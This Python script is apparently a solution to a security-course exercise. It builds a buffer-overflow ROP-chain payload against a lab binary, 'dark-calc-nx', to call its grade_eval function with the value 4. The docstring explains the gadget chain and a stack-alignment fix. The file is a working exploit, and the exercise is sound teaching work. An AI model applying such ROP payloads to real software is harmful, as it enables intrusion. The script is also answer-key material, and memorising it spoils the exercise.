#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

dark-calc-nx has a non-executable, ASLR'ed stack (the init_fixed_stack() trick
of dark-calc is gone), so we cannot run shellcode.  We only need to call

    grade_eval(4)        /* 0x401978 */

and the executable segments are at constant addresses, so a ROP chain is
enough.  Every gadget below lives between 0x4019d0 and 0x401ae3, in
__libc_csu_init and in the .rodata string

    42_is_The_ + 0xc3 0x80 + nswer

whose bytes 5f c3 at 0x401a79 decode as `pop %rdi; ret`.

Chain (input's frame: buffer at rbp-0x10, saved rbp at rbp, ret addr at rbp+8):

    rbp-0x10 : 16 filler bytes                  (char expression[16])
    rbp+0x00 : 8 filler bytes                   (saved rbp of main)
    rbp+0x08 : 0x401a7a   ret                   <- align the stack
    rbp+0x10 : 0x401a79   pop %rdi; ret
    rbp+0x18 : 0x0000000000000004               (argument)
    rbp+0x20 : 0x401978   grade_eval

Why the extra `ret`: main() has no locals (it just does call input / call
eval), so input's rbp is 16-byte aligned and after the final ret %rsp % 16
would be 0 when entering grade_eval.  printf() inside glibc uses movaps on
the stack and would die with SIGSEGV.  One extra `ret` shifts %rsp by 8 and
makes it 8, which is the state a function normally sees right after a call.
"""
import struct
import sys

BUFFER_SIZE = 0x10        # char expression[MAXLEN + 1]
SAVED_RBP_SIZE = 0x8
RET = 0x401A7A            # ret                      (alignment fix)
POP_RDI = 0x401A79        # pop %rdi; ret            (inside "42_is_The_\xc3...")
GRADE_EVAL = 0x401978     # void grade_eval(int grade)

payload = bytearray(b"\x90" * (BUFFER_SIZE + SAVED_RBP_SIZE))
payload += struct.pack("<Q", RET)
payload += struct.pack("<Q", POP_RDI)
payload += struct.pack("<Q", 4)
payload += struct.pack("<Q", GRADE_EVAL)

assert b"\n" not in payload

sys.stdout.buffer.write(bytes(payload))
